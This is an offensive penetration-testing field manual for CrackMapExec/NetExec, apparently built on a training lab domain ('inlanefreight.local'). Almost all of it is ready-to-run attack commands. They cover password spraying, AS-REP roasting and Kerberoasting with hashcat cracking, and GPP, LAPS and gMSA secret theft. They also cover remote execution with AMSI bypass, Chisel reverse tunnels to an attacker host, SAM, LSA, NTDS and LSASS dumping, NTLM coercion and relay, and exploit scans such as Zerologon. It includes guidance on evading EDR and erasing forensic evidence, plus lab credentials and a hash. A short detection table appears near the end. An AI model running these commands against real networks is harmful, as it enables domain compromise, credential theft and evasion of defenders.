# CrackMapExec (CME) — The Ultimate Lateral Movement Field Manual
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LATERAL_HUB]]

> [!TLDR]
> **WHEN:** You need absolute, exhaustive control over network lateral movement, enumeration, and exploitation across SMB, WinRM, MSSQL, LDAP, SSH, RDP, and FTP.
>
> **FLOW:** INITIAL ENUM → DOMAIN DISCOVERY → CREDENTIAL ACQUISITION → AUTHENTICATED ENUM → PRIVILEGE ASSESSMENT → LATERAL MOVEMENT → DOMAIN IMPACT → DATA & CLEANUP
>
> **PRIMARY CHECKS:** `cme smb 172.16.5.25` → `--gen-relay-list` → `--no-bruteforce` → `--asreproast` → `cmedb`
>
> **GOAL:** Map every host, validate every credential, dump every secret, and exploit every misconfiguration at scale using the exact syntax and flags documented in official CME methodologies. **Nothing is omitted.**

---

## 🎯 OBJECTIVE

Provide a 100% comprehensive, exhaustively detailed reference for CrackMapExec. This manual integrates **every single protocol, flag, module, and database command** into a tactical, 8-phase operational workflow. Each phase dictates exactly what to run, what to look for, and what to do next based on your findings.

---

# 1. INITIAL ENUMERATION — NO CREDENTIALS

> [!CHECK] **Goal:** Identify live hosts, SMB configurations, and relay opportunities without needing authentication.

### Checklist
- [ ] Run basic SMB enumeration to identify OS, SMB versions, and signing status.
- [ ] Generate a relay list to identify hosts that do not require SMB signing.
- [ ] Test for anonymous/null sessions.

### Commands
```bash
# Basic Host Discovery (OS version, SMB version, IP, Signing status)
cme smb 172.16.5.25

# Generate Relay List (Maps network, saves ONLY hosts that don't require SMB signing)
cme smb 172.16.5.25 --gen-relay-list output.txt

# Testing anonymous logon / Null sessions
cme smb 172.16.5.25 -u 'nop' -p ''
```

> [!CHECK] **Decision Branch:**
> - **Null session successful?** → Proceed to Phase 2 (Domain Discovery) using null session auth.
> - **Null session failed?** → Move to Phase 3 (Credential Acquisition) to find valid credentials via spraying or external OSINT.
> - **SMB Signing disabled?** → Note the IPs from `output.txt` for NTLM relay attacks later.

---

# 2. DOMAIN DISCOVERY

> [!CHECK] **Goal:** Identify parent/child domains, Domain Controllers (DCs), DNS records, trusts, and hostname resolution.

### Checklist
- [x] Enumerate domain computers and identify DCs.
- [x] Retrieve domain SID and network information.
- [x] Identify trust relationships and child domains.

### Commands
```bash
# Enumerate computers on the target domain (Identify DCs)
cme smb 172.16.5.25 -u forend -p Klmcargo2 --computers 
# (If null session worked in Phase 1):
cme smb 172.16.5.25 -u '' -p '' --computers

# Get domain SID
cme ldap 172.16.5.25 -u forend -p Klmcargo2 --get-sid

# Get DNS and IP information
cme ldap 172.16.5.25 -u forend -p Klmcargo2 -M get-network -o ALL=true
```

> [!CHECK] **Decision Branch:**
> - **Child domain discovered?** → Resolve its DC, test network reachability, query its directory if reachable, and separately investigate trust relationships.
> - **Multiple DCs identified?** → Target the PDC emulator first for NTDS dumps, but add all DCs to your target list for lateral movement.

---

# 3. CREDENTIAL ACQUISITION

> [!CHECK] **Goal:** Obtain valid credentials through password spraying, AS-REP roasting, or exploiting exposed credentials.

### Checklist
- [x] Perform safe password spraying to avoid lockouts.
- [x] Roast AS-REP hashes for users without pre-authentication.
- [x] Check for exposed credentials in GPP/SYSVOL (if anonymous/null access allows).

### Commands
```bash
# Safe Password Spraying (Tests one password per user line-by-line)
cme smb 172.16.5.25 -u <u_file> -p <p_file> --no-bruteforce

# Continue spraying even if a valid credential is found
cme smb 172.16.5.25 -u forend -p Klmcargo2 --continue-on-success

# Retrieve Kerberos 5 AS-REP etype 23 hash (Requires user list, can sometimes be done with null/low priv)
cme ldap ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -u forend -p Klmcargo2 --asreproast asreproast.out

# CRACKING COMMANDS (Hashcat)
hashcat -m 18200 asreproast.out /usr/share/wordlists/rockyou.txt --force

# Retrieves plaintext passwords pushed through Group Policy Preferences (GPP)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M gpp_password
```

> [!CHECK] **Decision Branch:**
> - **Valid credentials found?** → YES: Validate domain context and move to Phase 4. NO: Return to unauthenticated enumeration or try different password lists.
> - **AS-REP hash cracked?** → YES: Use the new plaintext password to authenticate. NO: Save the hash for later offline cracking and continue spraying.

---

# 4. AUTHENTICATED ENUMERATION

> [!CHECK] **Goal:** Map the network, users, shares, policies, and hunt for sensitive files using valid credentials.

### Checklist
- [ ] Enumerate active sessions, logged-on users, and domain users.
- [ ] Map shares, disks, and spider for sensitive files.
- [ ] Enumerate password policies, groups, and LDAP attributes.

### Commands
```bash
# --- SMB ENUMERATION ---
cme smb 172.16.5.25 -u forend -p Klmcargo2 --sessions             # Enumerate active sessions
cme smb 172.16.5.25 -u forend -p Klmcargo2 --shares               # Enumerate permissions on all shares
cme smb 172.16.5.25 -u forend -p Klmcargo2 --disks                # Enumerate disks on the target
cme smb 172.16.5.25 -u forend -p Klmcargo2 --loggedon-users       # Enumerate logged users on the target
cme smb 172.16.5.25 -u forend -p Klmcargo2 --users                # Enumerate domain users on the target
cme smb 172.16.5.25 -u forend -p Klmcargo2 --rid-brute [MAX_RID]  # Enumerate users by bruteforcing RID (Default: 4000)
cme smb 172.16.5.25 -u forend -p Klmcargo2 --groups               # Enumerate domain groups
cme smb 172.16.5.25 -u forend -p Klmcargo2 --local-group          # Enumerate local groups
cme smb 172.16.5.25 -u forend -p Klmcargo2 --pass-pol             # Enumerate Password policy of the domain
cme smb 172.16.5.25 -u forend -p Klmcargo2 --wmi "<QUERY>"        # Issue specified WMI query
cme smb 172.16.5.25 -u forend -p Klmcargo2 --wmi-namespace "<NS>" # WMI Namespace (default: root\cimv2)

# --- LDAP ENUMERATION ---
cme ldap 172.16.5.25 -u forend -p Klmcargo2 --users                   # Enumerate enabled domain users
cme ldap 172.16.5.25 -u forend -p Klmcargo2 --groups                  # Enumerate domain groups
cme ldap 172.16.5.25 -u forend -p Klmcargo2 --password-not-required   # Get list of users with flag PASSWD_NOTREQD
cme ldap 172.16.5.25 -u forend -p Klmcargo2 --trusted-for-delegation  # Get users/computers with flag TRUSTED_FOR_DELEGATION
cme ldap 172.16.5.25 -u forend -p Klmcargo2 --admin-count             # Get objects that had the value adminCount=1

nxc ldap  support.htb -u '' -p ''  --query   "(sAMAccountName=samaccnt)" "" #deeper info about users

# --- RDP ENUMERATION ---
cme rdp 172.16.5.25 -u forend -p Klmcargo2 --nla-screenshot           # If NLA is disabled, screenshot the login prompt
cme rdp 172.16.5.25 -u forend -p Klmcargo2 --screenshot               # Screenshot RDP if connection success
cme rdp 172.16.5.25 -u forend -p Klmcargo2 --screentime <SECONDS>     # Time to wait for desktop image
cme rdp 172.16.5.25 -u forend -p Klmcargo2 --res "WIDTHxHEIGHT"       # Resolution (Default: "1024x768")

# --- FILE OPERATIONS & SHARE HUNTING ---
cme smb 172.16.5.25 -u forend -p Klmcargo2 --spider <share_name> --pattern  "txt"       # Search for pattern
cme smb 172.16.5.25 -u forend -p Klmcargo2 --spider <share_name> --regex "pass|cred"    # Search using regex
cme smb 172.16.5.25 -u forend -p Klmcargo2 --spider <share_name> --content              # Enable content search
cme smb 172.16.5.25 -u forend -p Klmcargo2 --share <share_name> --get-file <remote> <local> # Get files
cme smb 172.16.5.25 -u forend -p Klmcargo2 --share <share_name> --put-file <local> <remote> # Put files
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL # Spider Plus
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M spider_plus -o READ_ONLY=false            # DANGER: Download all files
```

> [!CHECK] **Decision Branch:**
> - **Sensitive files or GPP found?** → YES: Extract credentials and restart Phase 3 with new creds. NO: Continue enumerating shares and users.
> - **Password policy allows spraying?** → YES: Return to Phase 3 and spray a new password. NO: Focus on Kerberoasting or share hunting.

---

# 5. PRIVILEGE ASSESSMENT

> [!CHECK] **Goal:** Distinguish between valid credentials, local admin, domain admin, and effective directory permissions.

### Checklist
- [ ] Check for `(Pwn3d!)` indicator (Local Admin).
- [ ] Enumerate LAPS passwords and gMSA.
- [ ] Check for delegation rights and DCSync privileges (ACLs).

### Commands
```bash
# Look for the magenta (Pwn3d!) indicator in standard SMB auth output
cme smb 172.16.5.25 -u forend -p Klmcargo2

# Retrieve all computers an account has access to read (LAPS passwords)
cme ldap 172.16.5.25 -u forend -p Klmcargo2 -M laps

# Enumerate GMSA passwords
cme ldap 172.16.5.25 -u forend -p Klmcargo2 --gmsa

# Read all ACEs of the target account
cme ldap 172.16.5.25 -u forend -p Klmcargo2 -M daclread -o TARGET=forend ACTION=read

# Read all objects with DCSync privileges
cme ldap 172.16.5.25 -u forend -p Klmcargo2 -M daclread -o TARGET_DN=<DN> ACTION=read RIGHTS=DCSync

# Get the machine account quota for a user
cme ldap 172.16.5.25 -u forend -p Klmcargo2 -M maq
```

> [!CHECK] **Decision Branch:**
> - **Do we have `(Pwn3d!)` (Local Admin)?** → YES: Proceed to Phase 6 (Lateral Movement) and Phase 7 (Secrets). NO: You only have standard user access. Look for escalation paths (LAPS, GMSA, ACL abuse, or Kerberoasting).
> - **DCSync or Delegation rights found?** → YES: You have Domain-Level impact capabilities. Proceed directly to Phase 7 to dump NTDS or abuse delegation.

---

# 6. LATERAL MOVEMENT

> [!CHECK] **Goal:** Determine which hosts and protocols accept your identity, execute commands, and establish tunnels.

### Checklist
- [ ] Execute remote commands via SMB, WinRM, or SSH.
- [ ] Bypass AMSI or change execution methods if blocked.
- [ ] Establish pivots (Chisel/Proxychains) for deeper network access.
- [ ] Manage RDP and target specific applications (KeePass).

### Commands
```bash
# --- REMOTE COMMAND EXECUTION ---
cme smb 172.16.5.25 -u forend -p Klmcargo2 -x <command>                 # Execute CMD (SMB)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -X <command>                 # Execute Powershell (SMB)
cme winrm 172.16.5.25 -u forend -p Klmcargo2 -x <command>               # Execute CMD (WinRM)
cme winrm 172.16.5.25 -u forend -p Klmcargo2 -X <command>               # Execute Powershell (WinRM)
cme ssh 172.16.5.25 -u forend -p Klmcargo2 -x <command>                 # Execute via SSH (Password)
cme ssh 172.16.5.25 -u forend -p Klmcargo2 --key-file <KEY_FILE> -x <command> # Execute via SSH (Key)

# Change Execution Method (Default: wmiexec. Options: smbexec, atexec)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -x <command> --exec-method <EXEC_METHOD>

# AMSI Bypass (Provide file with custom AMSI bypass script)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -X <command> --amsi-bypass <FILE>

# --- PIVOTING (PROXYCHAINS & CHISEL) ---
# Method 1: Attack Host as Chisel Server
chisel server --reverse
cme smb 172.16.5.25 -u forend -p Klmcargo2 -x "C:\Windows\Temp\chisel.exe client 172.16.5.200:8080 R:socks"

# Method 2: Target Machine as Chisel Server
cme smb 172.16.5.25 -u forend -p Klmcargo2 -x "C:\Windows\Temp\chisel.exe server --socks5"
chisel client 172.16.5.25:8080 socks

# --- KEEPASS & RDP MANAGEMENT ---
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M keepass_discover                                 # Locate KeePass config
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH=<PATH> # KeePass chain attack
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M rdp -o ACTION=enable                             # Enable RDP
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M rdp -o ACTION=disable                            # Disable RDP
```

> [!CHECK] **Decision Branch:**
> - **Execution blocked by EDR/AMSI?** → YES: Change `--exec-method` (try `smbexec` or `atexec`), use `--amsi-bypass`, or pivot to WinRM/SSH. NO: Proceed with command execution.
> - **Need to access restricted subnets?** → YES: Deploy Chisel, configure Proxychains, and route CME traffic through the SOCKS proxy.

---

# 7. DOMAIN-LEVEL IMPACT

> [!CHECK] **Goal:** Assess privileged access, extract secrets, coerce authentication, and validate domain compromise with minimal impact.

### Checklist
- [ ] Dump local secrets (SAM/LSA) and domain hashes (NTDS).
- [ ] Dump LSASS memory using evasive methods.
- [ ] Coerce authentication and capture NTLMv2 hashes.
- [ ] Kerberoast and exploit MSSQL privileges.
- [ ] Scan for critical vulnerabilities (Zerologon, NoPac, etc.).

### Commands
```bash
# --- EXTRACTING SECRETS ---
cme smb 172.16.5.25 -u forend -p Klmcargo2 --sam                # Dump Local SAM
cme smb 172.16.5.25 -u forend -p Klmcargo2 --lsa                # Dump Local LSA
cme smb 172.16.5.25 -u forend -p Klmcargo2 --ntds               # Dump NTDS.dit (drsuapi)
cme smb 172.16.5.25 -u forend -p Klmcargo2 --ntds vss           # Dump NTDS.dit (VSS)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M lsassy            # Dump LSASS (lsassy)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M procdump          # Dump LSASS (procdump)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M handlekatz        # Dump LSASS (handlekatz)
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M nanodump          # Dump LSASS (nanodump)

# --- STEALING HASHES & COERCION ---
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M slinky -o SERVER=172.16.5.200 NAME=<LNK_filename> # Slinky LNK
sudo responder -I tun0                                                               # Attacker: Responder
ntlmrelayx.py -t 172.16.5.25 -smb2support --no-http                                     # Attacker: Relay
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M drop-sc -o URL=\\\\172.16.5.200\\secret SHARE=<shared_folder> FILENAME=<filename> # Drop-SC

# --- KERBEROASTING & MSSQL ---
cme ldap ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -u forend -p Klmcargo2 --kerberoasting kerberoasting.out             # Kerberoast
hashcat -m 13100 kerberoasting.out /usr/share/wordlists/rockyou.txt --force        # Crack TGS
cme mssql 172.16.5.25 -u forend -p Klmcargo2 -M mssql_priv -o ACTION=privesc                   # MSSQL Privesc
cme mssql 172.16.5.25 -u forend -p Klmcargo2 -x "<command>"                                    # MSSQL xp_cmdshell

# --- VULNERABILITY SCANNING ---
cme smb 172.16.5.25 -M Zerologon                 # CVE-2020-1472
cme smb 172.16.5.25 -M PetitPotam                # PetitPotam
cme smb 172.16.5.25 -M ms17-010                  # EternalBlue
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M nopac       # CVE-2021-42278/42287
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M dfscoerce   # DFSCoerce
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M shadowcoerce# ShadowCoerce
```

> [!CHECK] **Decision Branch:**
> - **NTDS or LSASS dumped successfully?** → YES: Crack hashes offline, update CMEDB, and look for DA credentials. NO: Try an alternative dump method (e.g., switch from `procdump` to `nanodump`) or rely on coercion/relay.
> - **Coercion successful but relay failed?** → Check if SMB signing is enabled on the target. If yes, drop the relay and focus on cracking the captured hash or finding a signing-disabled target.

---

# 8. DATA MANAGEMENT AND CLEANUP

> [!CHECK] **Goal:** Track pivoted credentials, export artifacts, verify success, and clean up forensic footprints.

### Checklist
- [ ] Manage CMEDB workspaces and export credentials/shares.
- [ ] Verify downloaded files and execution logs.
- [ ] Clean up coercion artifacts (LNK files, SearchConnectors).
- [ ] Remove uploaded binaries and rollback exploited privileges.

### Commands
```bash
# --- CMEDB MANAGEMENT ---
workspace list                                        # List workspaces
workspace <workspace>                                 # Switch workspace
proto smb                                             # Access SMB database
creds                                                 # Display all creds
creds plaintext                                       # Display ONLY plaintext
creds hash                                            # Display ONLY hashes
hosts                                                 # Display accessed computers
shares                                                # Display shared folders
export creds detailed /tmp/creds.json                 # Export credentials
export shares detailed /tmp/shares.json               # Export shares
export local_admins detailed /tmp/admins.json         # Export Local Admins

# --- VERIFICATION ---
# Check CMEDB for newly captured hashes
cmedb > proto smb > creds hash
# Verify downloaded files
ls -la ~/.cme/spider_plus/

# --- CLEANUP ---
# Clean Slinky LNK files
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M slinky -o SERVER=172.16.5.200 NAME=<LNK_filename> CLEAN=YES
# Clean SearchConnector-ms files
cme smb 172.16.5.25 -u forend -p Klmcargo2 -M drop-sc -o CLEANUP=True FILENAME=<filename>
# Rollback MSSQL privileges
cme mssql 172.16.5.25 -u forend -p Klmcargo2 -M mssql_priv -o ACTION=rollback
# Remove uploaded tools
cme smb 172.16.5.25 -u forend -p Klmcargo2 -x "del C:\Windows\Temp\chisel.exe"
```

> [!WARNING] **Decision Branch:**
> - **Are all artifacts cleaned and data backed up?** → If NO, you risk losing captured credentials to local DB corruption or leaving forensic evidence for the blue team. Always export `cmedb` data and run `CLEAN=YES` before exiting.

---

# ⚡ QUICK REFERENCE

| Goal               | Exact Command Syntax                                                        |
| ------------------ | --------------------------------------------------------------------------- |
| **Anonymous Auth** | `cme smb 172.16.5.25 -u 'nop' -p ''`                                           |
| **Hash Auth**      | `cme smb 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe`                                 |
| **Kerberos Auth**  | `cme smb inlanefreight.local -u forend --kerberos`                                       |
| **Safe Spray**     | `cme smb 172.16.5.25 -u <users> -p <passs> --no-bruteforce`                    |
| **Continue Spray** | `cme smb 172.16.5.25 -u forend -p Klmcargo2 --continue-on-success`                |
| **RID Brute**      | `cme smb 172.16.5.25 -u forend -p Klmcargo2 --rid-brute 5000`                     |
| **Spider Plus**    | `cme smb 172.16.5.25 -u forend -p Klmcargo2 -M spider_plus -o READ_ONLY=false`    |
| **CMD Exec**       | `cme smb 172.16.5.25 -u forend -p Klmcargo2 -x "whoami"`                          |
| **PS Exec**        | `cme smb 172.16.5.25 -u forend -p Klmcargo2 -X "Get-Process"`                     |
| **Exec Method**    | `cme smb 172.16.5.25 -u forend -p Klmcargo2 -x "whoami" --exec-method smbexec`    |
| **Dump NTDS**      | `cme smb 172.16.5.5 -u forend -p Klmcargo2 --ntds vss`                            |
| **Dump LSASS**     | `cme smb 172.16.5.25 -u forend -p Klmcargo2 -M nanodump`                          |
| **Kerberoast**     | `cme ldap inlanefreight.local -u forend -p Klmcargo2 --kerberoasting out.txt`               |
| **ASREPRoast**     | `cme ldap inlanefreight.local -u forend -p Klmcargo2 --asreproast out.txt`                  |
| **Hashcat Kerb**   | `hashcat -m 13100 out.txt /usr/share/wordlists/rockyou.txt --force`         |
| **Hashcat ASREP**  | `hashcat -m 18200 out.txt /usr/share/wordlists/rockyou.txt --force`         |
| **MSSQL Privesc**  | `cme mssql 172.16.5.25 -u forend -p Klmcargo2 -M mssql_priv -o ACTION=privesc`    |
| **Export JSON**    | `cme smb 172.16.5.25 ... --export $(pwd)/out.txt && sed -i "s/'/\"/g" out.txt` |
| **Clean Slinky**   | `cme smb 172.16.5.25 ... -M slinky -o SERVER=IP NAME=file.lnk CLEAN=YES`       |

---

# 🛡️ DEFENSIVE NOTES

| Attack Vector | Detection Signature | Mitigation |
|---|---|---|
| **Password Spraying** | Spike in Event ID 4625 (Failed) followed by 4624 (Success) across multiple accounts. | Enforce account lockout; monitor distributed auth attempts. |
| **SMB Relay / Coercion** | Event ID 4624 (Logon Type 3) with NTLM from internal IPs; Responder/Slinky artifacts. | Enforce SMB Signing; disable NTLM; disable LLMNR/NetBIOS. |
| **LSASS Dumping** | Sysmon Event ID 10 (ProcessAccess) targeting `lsass.exe` by unknown processes. | Deploy EDR with behavioral LSASS protection; restrict `SeDebugPrivilege`. |
| **NTDS Extraction** | Event ID 4662 (Directory Service Access) for `DS-Replication-Get-Changes` by non-DC accounts. | Monitor DCSync activity; restrict replication rights strictly to DCs. |
| **CME Execution** | Sysmon Event ID 1 showing `wmiexec`, `smbexec`, or `atexec` spawning `cmd.exe`/`powershell.exe`. | Monitor for anomalous child processes of `svchost.exe` or `wmiprvse.exe`. |
| **Kerberoasting** | Event ID 4769 with RC4 (0x17) encryption or pre-auth disabled flags. | Enforce AES Kerberos encryption; use 25+ char passwords for SPN accounts. |

---

# 🧠 MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the network is flat."**  
> The vulnerability is **the combination of weak credentials, excessive privileges, and legacy authentication protocols that allow a single tool to automate the compromise of an entire domain.**

> [!TLDR]  
> **1. Enumerate targets → 2. Spray safely (`--no-bruteforce`) → 3. Hunt for `(Pwn3d!)` → 4. Harvest Hashes (`--asreproast`, `--kerberoasting`) → 5. Dump secrets (`-M nanodump`, `--ntds`) → 6. Exploit AD (`-M laps`, `-M daclread`) → 7. Export CMEDB (with `sed` fix) → 8. Clean up artifacts.**

> [!WARNING]  
> **CME is inherently noisy.** Password spraying without `--no-bruteforce` *will* lock out accounts. Modules like `procdump` or `slinky` generate massive forensic footprints. Always prefer evasive modules (`nanodump`, `lsassy`), use `--exec-method` wisely, and clean up coercion files (`CLEAN=YES`) before exiting. Export your `cmedb` data regularly, as local database corruption can result in total loss of captured credentials. **Leave no detail behind.**



> [!WARNING] **The "Firehose" Problem**
Dumping all attributes for all users will generate a **massive** amount of terminal output. You will see hundreds of lines per user containing things like `logonCount`, `lastLogonTimestamp`, `memberOf`, `objectGUID`, etc. 

**Pro-Tip:** Always pipe this to a file or grep it, otherwise it will flood your screen and you'll miss the actual goodies.
```bash
# Save it to a file to read later
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 -M query -o QUERY="(objectClass=user)" ATTR=* > all_users_raw.txt

# Or, grep specifically for the fields you actually care about (like info, description, or comments)
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 -M query -o QUERY="(objectClass=user)" ATTR=* | grep -iE "info|description|comment|password" -B 2 -A 2
```

>[!QUESTION] **The Native Linux Alternative (`ldapsearch`)**
If you ever drop into a Linux shell on the box and don't have NetExec installed, `ldapsearch` does this natively. By default, if you don't specify which attributes you want at the end of the command, it returns **all** of them:

```bash
ldapsearch -x -H ldap://172.16.5.25 -D 'inlanefreight.local\forend' -w 'Klmcargo2' -b "DC=inlanefreight.local,DC=<local>" "(objectClass=user)" > full_ldap_dump.txt
```

> [!DONE] **Field Manual Update**
Add this to your `Active Directory/Enumeration/LDAP` notes:

**Raw LDAP Dumping:**
- [ ] **NetExec (Specific Users/Attrs):** `nxc ldap 172.16.5.25 -u forend -p Klmcargo2 -M query -o QUERY="(sAMAccountName=targetuser)" ATTR=*`
- [ ] **NetExec (All Users/All Attrs):** `nxc ldap 172.16.5.25 -u forend -p Klmcargo2 -M query -o QUERY="(objectClass=user)" ATTR=*`
- [ ] **Rule of Thumb:** Never just run a raw dump to the terminal. Always output to a file (`> dump.txt`) or grep for keywords (`info`, `desc`, `pass`, `admin`) to filter out the noise of standard AD metadata.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LATERAL_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🧂 13_Pass_The_Hash]] · [[🛜 NXC]]
